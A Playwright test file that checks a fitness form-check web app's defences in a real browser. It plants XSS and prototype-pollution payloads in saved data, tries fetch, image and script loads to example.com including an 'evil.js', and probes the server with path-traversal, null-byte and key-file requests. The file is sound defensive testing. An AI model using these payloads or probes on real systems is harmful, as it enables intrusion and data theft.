/**
 * Security checks that need a real browser and the real local server.
 *
 * The unit tests already check the rules on paper (no risky code patterns, the
 * security policy text, the server's allow-list). These tests check they hold in
 * practice.
 */
import { test, expect } from '@playwright/test';
import { loadPage, waitForApp, jumpToWorkout, cspViolations } from './_helpers';

const HOSTILE = '<img src=x onerror="window.__xss=1">';

test.describe('security', () => {
  test('hostile saved data is shown as plain text, never run', async ({ page }) => {
    // Anything in the browser's saved data is treated as untrusted: other pages on the
    // same site address share it, and a calibration file can come from anywhere.
    await page.addInitScript((bad) => {
      localStorage.setItem('formcheck_sessions', JSON.stringify([
        { date: bad, timestamp: 1, sets: [{ exercise: bad, reps: 5, avgScore: 90, time: bad, id: bad }] },
        { date: 'All bad', timestamp: bad, sets: [{ exercise: bad, reps: bad, avgScore: bad, time: bad, id: bad }, bad] },
        { date: 'Mon, Dec 21', timestamp: 2, sets: [{ exercise: '<script>window.__xss=1</script>', reps: 5, avgScore: 90, time: '<svg onload="window.__xss=1">' }] },
      ]));
      localStorage.setItem('formcheck_templates', JSON.stringify([{ name: bad, exercises: ['squat', bad], saved: 1 }]));
      localStorage.setItem('formcheck_calibration', JSON.stringify({ v: 2, savedAt: bad, data: { squat: { knee_down: bad }, [bad]: { x: 1 }, __proto__: { polluted: 1 } } }));
      localStorage.setItem('formcheck_prefs', JSON.stringify({ voice: bad, restSec: bad, facing: bad, mirror: bad, lastExercise: bad }));
    }, HOSTILE);
    const dialogs: string[] = [];
    page.on('dialog', d => { dialogs.push(d.message()); d.dismiss(); });

    const problems = await loadPage(page);
    await jumpToWorkout(page);

    await page.locator('#btn-log').click();
    await page.locator('#log-tabs [data-tab="history"]').click();
    await expect(page.locator('#history-entries')).toContainText('<img src=x');   // visible as text
    await page.locator('#log-tabs [data-tab="charts"]').click();
    await page.locator('#btn-close-log').click();

    await page.locator('#btn-templates').click();
    await expect(page.locator('#template-list')).toContainText('<img src=x');
    await page.locator('#btn-close-templates').click();

    await page.locator('#btn-settings').click();
    await expect(page.locator('#settings-sheet')).toBeVisible();

    const state = await page.evaluate(() => ({
      xss: (window as any).__xss,
      polluted: ({} as any).polluted,
      injected: document.querySelectorAll('img, iframe, object, embed, svg[onload], [onerror], [onclick]').length,
      scripts: document.scripts.length,
    }));
    expect(state.xss, 'injected code ran').toBeUndefined();
    expect(state.polluted, 'prototype pollution').toBeUndefined();
    expect(state.injected, 'injected elements').toBe(0);
    expect(state.scripts, 'script tags on the page').toBe(2);   // the pose library + the app
    expect(dialogs).toEqual([]);
    expect(problems.errors).toEqual([]);
  });

  test('the security policy really blocks sending data out', async ({ page }) => {
    await loadPage(page);
    await waitForApp(page);
    const blocked = await page.evaluate(async () => {
      const results: Record<string, boolean> = {};
      try { await fetch('https://example.com/collect?d=1'); results.fetch = false; } catch { results.fetch = true; }
      results.image = await new Promise<boolean>(resolve => {
        const img = new Image();
        img.onload = () => resolve(false);
        img.onerror = () => resolve(true);
        img.src = 'https://example.com/pixel.gif?d=1';
      });
      results.script = await new Promise<boolean>(resolve => {
        const s = document.createElement('script');
        s.onload = () => resolve(false);
        s.onerror = () => resolve(true);
        s.src = 'https://example.com/evil.js';
        document.head.appendChild(s);
      });
      try { new Function('return 1')(); results.eval = false; } catch { results.eval = true; }
      return results;
    });
    expect(blocked).toEqual({ fetch: true, image: true, script: true, eval: true });
    expect((await cspViolations(page)).length).toBeGreaterThanOrEqual(3);
  });

  test('the real pose model loads from this site only, inside the security policy', async ({ page }) => {
    test.setTimeout(60_000);
    const problems = await loadPage(page, { realModel: true });
    await jumpToWorkout(page);
    // The model has finished loading once it has answered its first camera frame.
    await expect.poll(() => page.evaluate(() => (window as any).__fc.state.modelReady), { timeout: 45_000 }).toBe(true);
    expect(problems.external, 'requests to other servers').toEqual([]);
    expect(problems.failed, 'failed requests').toEqual([]);
    expect(problems.errors, 'script errors').toEqual([]);
    expect(await cspViolations(page), 'security-policy violations').toEqual([]);
  });

  test('the camera is opened once, video only — never the microphone', async ({ page }) => {
    await page.addInitScript(() => {
      (window as any).__gum = [];
      const real = navigator.mediaDevices.getUserMedia.bind(navigator.mediaDevices);
      navigator.mediaDevices.getUserMedia = (c: MediaStreamConstraints) => { (window as any).__gum.push(c); return real(c); };
    });
    await loadPage(page);
    await jumpToWorkout(page);
    const calls = await page.evaluate(() => (window as any).__gum as MediaStreamConstraints[]);
    expect(calls.length).toBe(1);
    expect(calls[0].audio).toBe(false);
    expect(calls[0].video).toBeTruthy();
  });

  test('the local server hands out the app and nothing else', async ({ page, request }) => {
    const ok = await request.get('/');
    expect(ok.status()).toBe(200);
    const headers = ok.headers();
    expect(headers['x-content-type-options']).toBe('nosniff');
    expect(headers['x-frame-options']).toBe('DENY');
    expect(headers['referrer-policy']).toBe('no-referrer');
    expect(headers['server'] ?? '').not.toMatch(/python/i);

    for (const path of ['/key.pem', '/cert.pem', '/.git/config', '/.gitignore', '/server.py', '/tests.js', '/roadmap.md',
      '/package.json', '/assets/', '/vendor/', '/vendor/mediapipe-pose/', '/vendor/mediapipe-pose/README.md',
      '/vendor/mediapipe-pose/..%2f..%2fserver.py', '/index.html%00.pem', '/index.html/', '/INDEX.HTML']) {
      const res = await request.get(path);
      expect(res.status(), path).toBe(404);
    }
    for (const method of ['post', 'put', 'delete'] as const) {
      const res = await request[method]('/index.html', { data: 'x' });
      expect(res.status(), method).toBe(405);
    }
    await loadPage(page);   // and the page still works after all that
    await waitForApp(page);
  });
});
